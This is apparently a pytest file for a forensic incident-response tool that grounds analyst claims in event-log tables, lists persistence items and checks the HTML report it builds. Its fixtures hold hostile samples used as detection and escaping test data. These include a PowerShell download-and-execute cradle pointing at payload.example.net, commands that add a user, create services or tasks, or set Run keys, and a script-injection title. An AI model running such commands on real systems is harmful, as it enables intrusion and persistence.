"""The change list is built by code, and a gold claim has to mean something."""
import csv
import importlib.util
import json
from pathlib import Path

import pytest

from mcp_server.tools import changes, grounding

_SPEC = importlib.util.spec_from_file_location(
    "report", Path(__file__).resolve().parent.parent / "scripts" / "generate_html_report.py")
report = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(report)


def _csv(path: Path, rows: list[dict]) -> str:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(fh, fieldnames=list(rows[0]))
        writer.writeheader()
        writer.writerows(rows)
    return str(path)


# ── proof check ──────────────────────────────────────────────────────────────

SCRIPT = "IEX (New-Object Net.WebClient).DownloadString('http://payload.example.net/a') " + "x" * 3000


@pytest.fixture
def table(tmp_path):
    return _csv(tmp_path / "evtx.csv", [
        {"TimeCreated": "2020-01-02 03:04:05.1", "PayloadData1": "Path: ", "PayloadData2": SCRIPT},
        {"TimeCreated": "2020-01-02 03:05:00.0", "PayloadData1": "Name: ExampleService",
         "PayloadData2": "C:\\Temp\\sample.exe"},
    ])


def _status(table, claim, values, contains=()):
    return grounding._apply_tier2_csv_check(
        {}, [table], values, "d", "id", "EvtxECmd", base_note="",
        contains=list(contains), claim=claim,
    ).status


def test_time_plus_empty_label_proves_nothing(table):
    assert _status(table, "credential tool ran", ["2020-01-02 03:04:05.1", "Path: "]) == "ATTESTED_ONLY"


def test_word_in_long_cell_grounds_a_claim(table):
    assert _status(table, "script from payload.example.net",
                   ["2020-01-02 03:04:05.1"], ["payload.example.net"]) == "GROUNDED"


def test_word_that_is_not_on_the_row_is_contradicted(table):
    assert _status(table, "script", ["2020-01-02 03:04:05.1"], ["mimikatz"]) == "CONTRADICTED"


def test_claim_naming_something_absent_from_the_row_is_not_grounded(table):
    values = ["2020-01-02 03:05:00.0", "Name: ExampleService"]
    assert _status(table, "ExampleService runs sample.exe", values) == "GROUNDED"
    assert _status(table, "ExampleService runs other.exe", values) == "ATTESTED_ONLY"
    assert _status(table, "ExampleService called 192.0.2.10", values) == "ATTESTED_ONLY"


def test_a_process_name_cut_off_by_memory_still_counts(tmp_path):
    table = _csv(tmp_path / "m.csv", [{"PID": "4321", "Owner": "longprocessnam"}])
    values = ["4321", "longprocessnam"]
    assert _status(table, "longprocessname.exe is PID 4321", values) == "GROUNDED"
    assert _status(table, "otherprocessname.exe is PID 4321", values) == "ATTESTED_ONLY"


@pytest.fixture
def who(tmp_path):
    return _csv(tmp_path / "who.csv", [
        {"TimeCreated": "2020-01-02 03:00:00", "UserName": "dom\\alice", "Task": "\\NightJob"},
        {"TimeCreated": "2020-01-02 04:00:00", "UserName": "dom\\bobby", "Task": "\\Other Job"},
    ])


@pytest.mark.parametrize("claim, status", [
    ("alice made a task", "GROUNDED"),
    ("dom\\alice made \\NightJob", "GROUNDED"),
    ("bobby made a task", "ATTESTED_ONLY"),
    ("dom\\bobby made a task", "ATTESTED_ONLY"),
    ("the task \\Updater was made", "ATTESTED_ONLY"),
    ("the task 'Other Job' was made", "ATTESTED_ONLY"),
    ("the account's task was made by the system", "GROUNDED"),
    ("a file under Temp\\Tools was made", "GROUNDED"),        # a folder, not an account
])
def test_accounts_tasks_and_quoted_text_must_be_on_the_row(who, claim, status):
    assert _status(who, claim, ["2020-01-02 03:00:00", "\\NightJob"]) == status


def test_contains_does_not_match_inside_a_longer_name(tmp_path):
    table = _csv(tmp_path / "t.csv", [{"a": "2020-01-02 03:04:05", "b": "C:\\x\\sample.exe.bak"}])
    assert grounding._verify_exact_value_in_csv([table], ["2020-01-02 03:04:05"], ["sample.exe"])[0] is False


def test_short_contains_word_is_rejected():
    with pytest.raises(grounding.GroundingSchemaError):
        grounding.validate_evidence_quotes(
            {"id": "F", "evidence_quotes": [{"tool": "t", "claim": "c", "contains": "exe"}]})


# ── change list ──────────────────────────────────────────────────────────────

def _ps(command, host, **params):
    # The layout of a real record: comma separated, with Out-Default after it.
    text = f'CommandInvocation({command}): "{command}", ' + "".join(
        f'ParameterBinding({command}): name="{k}"; value="{v}", ' for k, v in params.items()
    ) + ('CommandInvocation(Out-Default): "Out-Default", '
         'ParameterBinding(Out-Default): name="Transcript"; value="True", ')
    return {"EventId": "4103", "Provider": "Microsoft-Windows-PowerShell", "UserName": "d\\someuser",
            "PayloadData1": f"Command Name: {command}", "PayloadData2": f"Host Application = {host}",
            "Payload": json.dumps({"EventData": {"Data": [{"@Name": "Payload", "#text": text}]}})}


_REMOTE = "C:\\Windows\\system32\\wsmprovhost.exe -Embedding"
_ROW = dict.fromkeys(["Payload", "TimeCreated", "EventId", "Provider", "UserName", "PayloadData1",
                      "PayloadData2", "PayloadData3", "ExecutableInfo"], "")


@pytest.fixture
def case(tmp_path, monkeypatch):
    analysis = tmp_path / "analysis"
    (analysis / "evtx").mkdir(parents=True)
    (analysis / "evtx" / "System.evtx").write_bytes(b"x")
    (analysis / "SOFTWARE").write_bytes(b"x")
    task = analysis / "Tasks" / "Nightly Job"
    task.parent.mkdir()
    task.write_text(
        '<?xml version="1.0" encoding="UTF-16"?><Task xmlns="urn:x"><RegistrationInfo>'
        "<Date>2020-01-02T03:00:00</Date><Author>someuser</Author></RegistrationInfo><Actions>"
        "<Exec><Command>cmd.exe</Command><Arguments>/c sample.bat</Arguments></Exec></Actions></Task>",
        encoding="utf-16")
    (analysis / "Tasks" / "bomb").write_text('<!DOCTYPE x [<!ENTITY a "b">]><Task/>', encoding="utf-8")

    def fake_events(evtx_path, event_ids, output_dir, include_all):
        _csv(Path(output_dir) / "evtx.csv", [
            {**_ROW, "TimeCreated": "2020-01-02 03:00:00", "EventId": "106",
             "Provider": "Microsoft-Windows-TaskScheduler", "UserName": "someuser", "PayloadData1": "Task: \\Nightly Job"},
            {**_ROW, "TimeCreated": "2020-01-03 00:00:00", "EventId": "7045",
             "Provider": "Service Control Manager", "PayloadData1": "Name: Helper_1a2b3", "ExecutableInfo": "C:\\Temp\\sample.exe"},
            {**_ROW, "TimeCreated": "2020-01-04 00:00:00", "EventId": "7045",
             "Provider": "Service Control Manager", "PayloadData1": "Name: Helper_9f8e7", "ExecutableInfo": "C:\\Temp\\sample.exe"},
            {**_ROW, "TimeCreated": "2020-01-02 06:00:00",
             **_ps("Start-Process", _REMOTE, FilePath="cmd.exe", ArgumentList="/c sample.bat")},
            {**_ROW, "TimeCreated": "2020-01-02 06:00:01", **_ps("Get-ChildItem", _REMOTE)},
            {**_ROW, "TimeCreated": "2020-01-02 06:00:02", **_ps("Remove-Item", "powershell.exe")},
            # Another component using the same number is not a new task.
            {**_ROW, "TimeCreated": "2020-01-02 04:00:00", "EventId": "106",
             "Provider": "Microsoft-Windows-Forwarding"},
            # A new task is listed even if it hides under \\Microsoft\\.
            {**_ROW, "TimeCreated": "2020-01-02 05:00:00", "EventId": "106",
             "Provider": "Microsoft-Windows-TaskScheduler",
             "PayloadData1": "Task: \\Microsoft\\Hidden"},
        ])
        return {"error": None}

    def fake_registry(hive_dir, output_dir, include_all):
        _csv(Path(output_dir) / "x" / "registry_TaskCache.csv", [
            {"Path": "\\Microsoft\\Windows\\Builtin", "CreatedOn": "2019-05-01 00:00:00", "Author": ""},
            {"Path": "\\Nightly Job", "CreatedOn": "2020-01-02 03:00:00", "Author": "someuser"},
        ])
        return {"error": None}

    def fake_hayabusa(evtx_dir, output_path, min_level):
        _csv(Path(output_path), [
            {"Timestamp": "2020-01-02 07:00:00.000 +00:00", "RuleTitle": "Made-up Rule",
             "Level": "high", "Details": "Cmdline: sample.exe"},
            {"Timestamp": "2020-01-02 08:00:00.000 +00:00", "RuleTitle": "Made-up Rule",
             "Level": "high", "Details": "Cmdline: sample.exe -x"},
            {"Timestamp": "2020-01-02 09:00:00.000 +00:00", "RuleTitle": "Quieter Rule",
             "Level": "med", "Details": ""},
        ])
        return {}

    monkeypatch.setattr(changes, "parse_hayabusa", fake_hayabusa)
    monkeypatch.setattr(changes, "parse_event_logs", fake_events)
    monkeypatch.setattr(changes, "parse_registry", fake_registry)
    return analysis


def test_lists_everything_without_being_told_what_to_look_for(case):
    result = changes.list_persistence(str(case))
    kinds = {(i["kind"], i["name"]) for i in result["items"]}
    assert ("scheduled task created", "\\Nightly Job") in kinds
    assert ("scheduled task created", "\\Microsoft\\Hidden") in kinds
    assert ("scheduled task (registry)", "\\Nightly Job") in kinds
    task_file = next(i for i in result["items"] if i["kind"] == "scheduled task (file)")
    assert task_file["runs"] == "cmd.exe /c sample.bat"
    # The two per-user copies of one service are one row.
    assert [i["count"] for i in result["items"] if i["kind"] == "service installed"] == [2]
    assert not any("Builtin" in i["name"] for i in result["items"])
    assert all(i["name"] for i in result["items"])
    assert any("built-in" in note for note in result["not_checked"])
    assert any("bomb" in note for note in result["not_checked"])


def test_lists_what_was_run_remotely(case):
    result = changes.list_persistence(str(case))
    remote = [i for i in result["items"] if i["kind"] == "remote PowerShell command"]
    assert [(i["name"], i["account"], i["runs"]) for i in remote] == [
        ("Start-Process", "d\\someuser", "FilePath=cmd.exe; ArgumentList=/c sample.bat")]
    assert any("1 remote PowerShell records" in note for note in result["not_checked"])


def test_listed_item_can_be_cited_as_proof(case):
    result = changes.list_persistence(str(case))
    values = ["2020-01-02 03:00:00", "\\Nightly Job"]
    assert grounding._verify_exact_value_in_csv([result["csv_file"]], values)[0]


def test_time_window(case):
    names = {i["name"] for i in changes.list_persistence(str(case), since="2020-01-03")["items"]}
    assert names == {"Helper_1a2b3"}


def test_missing_sources_are_reported(tmp_path):
    (tmp_path / "analysis").mkdir()
    result = changes.list_persistence(str(tmp_path / "analysis"))
    notes = " ".join(result["not_checked"])
    assert "no .evtx" in notes and "no SYSTEM or SOFTWARE" in notes and "task files" in notes


def test_folder_outside_the_case_is_refused(tmp_path, monkeypatch):
    (tmp_path / "case").mkdir()
    monkeypatch.setenv("CASEFILE_CASE_ROOT", str(tmp_path / "case"))
    assert changes.list_persistence(str(tmp_path))["error"]


# ── report ───────────────────────────────────────────────────────────────────

def test_report_escapes_evidence_and_loads_nothing(case):
    root = case.parent
    (root / "findings.json").write_text(json.dumps([{
        "id": "F-1", "title": "<script>alert(1)</script>", "confidence": "INFERRED",
        "observation": "ran tool.exe -k AB12&CD34;EF56GH78 and svchost.exe -k LocalServiceNetwork",
        "interpretation": "i"}]), encoding="utf-8")
    (root / "timeline.json").write_text(json.dumps([
        {"timestamp": "2020-01-02T03:00:00Z", "description": "task made"}]), encoding="utf-8")
    page = report.build(root).read_text(encoding="utf-8")
    assert "<script>" not in page and "&lt;script&gt;" in page
    assert "http://" not in page and "https://" not in page
    assert "[key hidden]" in page and "EF56GH78" not in page
    assert "-k LocalServiceNetwork" in page
    assert "2020-01-02T03:00:00Z" in page
    assert "Nightly Job" in page          # listed by code, though no finding names it
    assert "never read: Prefetch" in page


# ── Sysmon, start-up folders, WMI database, rule warnings ────────────────────

def _event(eid, provider, **fields):
    return {**_ROW, "TimeCreated": "2020-01-02 03:00:00", "EventId": eid, "Provider": provider,
            "Payload": json.dumps({"EventData": {"Data": [
                {"@Name": k, "#text": v} for k, v in fields.items()]}})}


def _names(rows):
    return [(i["kind"], i["name"]) for i in changes._from_events(rows, "f")[0]]


@pytest.mark.parametrize("target, listed", [
    ("HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater", True),
    ("HKLM\\System\\CurrentControlSet\\Services\\demo\\ImagePath", True),
    ("HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell", True),
    ("HKU\\S-1-5-21-1\\Software\\Classes\\CLSID\\{0}\\InprocServer32\\(Default)", True),
    ("HKLM\\SOFTWARE\\Vendor\\Settings\\Theme", False),
])
def test_sysmon_registry_writes_to_autorun_places_are_listed(target, listed):
    rows = [_event("13", "Microsoft-Windows-Sysmon", TargetObject=target, Details="x.exe")]
    assert bool(_names(rows)) is listed


@pytest.mark.parametrize("command, listed", [
    ("schtasks.exe /create /tn demo /tr x.exe", True),
    ("sc.exe create demo binPath= x.exe", True),
    ("net user someone Passw0rd /add", True),
    ('reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v a /d x', True),
    ("schtasks.exe /query", False),
    ("net user", False),
    ("notepad.exe notes.txt", False),
])
def test_commands_that_make_something_stay_are_listed(command, listed):
    for eid, provider in (("1", "Microsoft-Windows-Sysmon"),
                          ("4688", "Microsoft-Windows-Security-Auditing")):
        rows = [_event(eid, provider, CommandLine=command, Image="C:\\x\\tool.exe")]
        assert bool(_names(rows)) is listed


def test_task_event_gives_the_name_and_what_it_runs():
    xml = "&lt;Task&gt;&lt;Command&gt;cmd.exe&lt;/Command&gt;&lt;Arguments&gt;/c x.bat&lt;/Arguments&gt;&lt;/Task&gt;"
    row = {**_event("4698", "Microsoft-Windows-Security-Auditing", TaskContent=xml),
           "PayloadData1": "TaskName: \\Demo"}
    item = changes._from_events([row], "f")[0][0]
    assert (item["name"], item["runs"]) == ("\\Demo", "cmd.exe /c x.bat")


def test_wmi_values_are_unquoted_and_bindings_named():
    rows = [_event("20", "Microsoft-Windows-Sysmon", Name=' "demo"', Destination=' "cmd /c x"'),
            _event("21", "Microsoft-Windows-Sysmon",
                   Filter='"\\\\.\\ROOT\\subscription:__EventFilter.Name=\\"trigger\\""')]
    assert [(i["name"]) for i in changes._from_events(rows, "f")[0]] == ["demo", "trigger"]


def test_a_com_settings_value_is_not_an_autorun():
    rows = [_event("13", "Microsoft-Windows-Sysmon", Details="Apartment",
                   TargetObject="HKU\\S-1-5-21-1_CLASSES\\CLSID\\{0}\\InprocServer32\\ThreadingModel")]
    assert _names(rows) == []


def test_sysmon_startup_file_and_wmi_are_listed():
    startup = "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp\\a.lnk"
    rows = [_event("11", "Microsoft-Windows-Sysmon", TargetFilename=startup),
            _event("20", "Microsoft-Windows-Sysmon", Name='"demo"', Destination='"cmd /c x"'),
            _event("13", "Another-Provider", TargetObject="HKLM\\x\\CurrentVersion\\Run\\a")]
    assert _names(rows) == [("start-up folder file", startup), ("WMI subscription", "demo")]


def test_startup_folder_wmi_database_and_rule_warnings(case):
    startup = case / "Startup" / "AllUsers" / "tool.lnk"
    startup.parent.mkdir(parents=True)
    startup.write_bytes(b"x")
    (case / "OBJECTS.DATA").write_bytes(
        b'\x00__EventFilter.Name="demoFilter"\x00CommandLineEventConsumer.Name="demoConsumer"\x00')
    result = changes.list_persistence(str(case))
    kinds = {(i["kind"], i["name"]) for i in result["items"]}
    assert ("start-up folder file", "AllUsers\\tool.lnk") in kinds
    assert ("WMI subscription (database)", "demoFilter") in kinds
    assert ("WMI subscription (database)", "demoConsumer") in kinds
    assert [(w["name"], w["count"]) for w in result["rule_warnings"]] == [("Made-up Rule", 2)]
    assert any("1 medium-level" in n for n in result["not_checked"])
    assert grounding._verify_exact_value_in_csv(
        [result["csv_file"]], ["Made-up Rule", "rule warning (high)"])[0]


def test_report_shows_rule_warnings_apart(case):
    root = case.parent
    (root / "findings.json").write_text("[]", encoding="utf-8")
    page = report.build(root).read_text(encoding="utf-8")
    section = page.split("rule scanner, run by code")[1].split("Everything created")[0]
    assert "Made-up Rule" in section
    assert "Made-up Rule" not in page.split("Everything created")[1]


def test_outbound_rows_reach_the_result_the_csv_and_the_report(case, monkeypatch):
    def fake_events(evtx_path, event_ids, output_dir, include_all):
        _csv(Path(output_dir) / "events.csv", [{
            "EventId": "1024", "Provider": "Microsoft-Windows-TerminalServices-ClientActiveXCore",
            "TimeCreated": "2020-01-02 03:00:00", "Computer": "pc1.example.org",
            "UserId": "S-1-5-21-1", "UserName": "",
            "Payload": '{"EventData":{"Data":[{"@Name":"Value","#text":"farbox"}]}}'}])
        return {"error": None}

    monkeypatch.setattr(changes, "parse_event_logs", fake_events)
    result = changes.list_persistence(str(case))
    assert [o["name"] for o in result["outbound"]] == ["farbox"]
    assert not any("source_file" in row for row in result["outbound"] + result["items"])
    assert grounding._verify_exact_value_in_csv(
        [result["csv_file"]], ["farbox", "outbound: Remote Desktop"])[0]
    (case.parent / "findings.json").write_text("[]", encoding="utf-8")
    page = report.build(case.parent).read_text(encoding="utf-8")
    section = page.split("did to other computers, listed by code")[1].split("<h2>")[0]
    assert "farbox" in section
    assert "farbox" not in page.split("Everything created or set to start")[1]
